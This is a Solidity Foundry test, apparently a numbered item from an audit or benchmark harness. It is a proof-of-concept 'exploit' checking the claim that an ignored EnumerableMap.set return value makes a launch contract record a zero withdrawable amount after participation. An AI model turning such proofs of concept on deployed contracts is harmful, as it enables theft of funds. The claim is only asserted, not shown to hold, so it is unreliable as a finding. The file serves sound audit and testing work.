// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupFinalizingGroup();
        _doParticipate();

        // Claim: the ignored return value of EnumerableMap.set means the update
        // silently failed, leaving the withdrawable amount at zero.
        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertEq(withdrawable, 0, "set did not silently fail");
    }

    function _setupFinalizingGroup() private {
        LaunchGroupSettings memory settings =
            _setupLaunchGroupWithStatus(testLaunchGroupId, LaunchGroupStatus.PENDING);
        settings.finalizesAtParticipation = true;
        _updateLaunchGroupSettings(settings);
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.ACTIVE);
    }

    function _doParticipate() private {
        ParticipationRequest memory request = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(request));
        uint256 amount = _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(request, sig);
        vm.stopPrank();
    }
}
